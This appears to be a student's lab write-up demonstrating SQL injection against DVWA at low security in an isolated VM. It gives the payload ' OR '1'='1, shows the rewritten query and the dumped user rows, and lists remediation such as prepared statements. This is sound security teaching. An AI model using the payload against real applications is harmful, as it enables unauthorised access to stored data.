# Task 3: SQL Injection (DVWA Low Security)

## Objective
Demonstrate an SQL Injection vulnerability on a deliberately vulnerable web application (DVWA) set to low security, and explain why it works and how to fix it.

## Lab Setup
| Item | Detail |
|---|---|
| Target | DVWA on Metasploitable 2, 192.168.56.104 |
| Attacker | Kali Linux VM, Firefox browser |
| DVWA Security Level | Low |
| Vulnerable page | SQL Injection module, User ID field |

## Steps
1. Logged into DVWA as `admin` and set **DVWA Security** to **low**.
2. Opened the **SQL Injection** page (`/dvwa/vulnerabilities/sqli/`).
3. Entered a normal numeric User ID first to see expected single-row behaviour.
4. Entered the payload below in the User ID field and clicked Submit.

### Payload Used
```
' OR '1'='1
```

## How the Injection Works
The application builds its SQL query by directly concatenating the User ID input, with no sanitisation. The intended query looks like:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '1';
```

With the payload inserted, the query actually sent to the database becomes:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '' OR '1'='1';
```

`'1'='1'` always evaluates to true, so the `OR` makes the `WHERE` clause match **every row** in the table, regardless of the real User ID. The database returns the full `users` table instead of a single record.

## Result
The injected query dumped every user in the table:

```
ID: ' OR '1'='1    First name: admin     Surname: admin
ID: ' OR '1'='1    First name: Gordon    Surname: Brown
ID: ' OR '1'='1    First name: Hack      Surname: Me
ID: ' OR '1'='1    First name: Pablo     Surname: Picasso
ID: ' OR '1'='1    First name: Bob       Surname: Smith
```

## Evidence
![SQL Injection page at low security, before injection](dvwa_on_low_security.png)
![Payload entered in the User ID field](sql_injection.png)
![All user records returned after injection](dvwa_high_security.png)

## Impact
An attacker with no valid credentials or knowledge of real User IDs can retrieve the entire contents of the `users` table through a single input field. If this table stored session tokens, emails or hashed passwords, all of it would be exposed in the same way.

## Remediation
- **Use parameterised queries / prepared statements.** Never concatenate user input directly into SQL. Example (PHP/PDO):
  ```php
  $stmt = $pdo->prepare("SELECT first_name, last_name FROM users WHERE user_id = ?");
  $stmt->execute([$id]);
  ```
- **Validate and whitelist input.** A User ID field should only accept integers; reject anything else before it reaches the query.
- **Least privilege.** The database account used by the web app should not have rights beyond what it needs (no `DROP`, no access to unrelated tables).
- **Generic error messages.** Don't return raw database errors to the browser, since they help attackers refine payloads.
- **Defence in depth.** A Web Application Firewall (WAF) can catch common injection patterns as an additional layer, not a replacement for fixing the code.

## Demo Video
[Watch the demo](PASTE_VIDEO_LINK_HERE)

## Scope
Performed only against DVWA running in my own isolated lab VM. Do not use these techniques against applications you do not own or have authorisation to test.
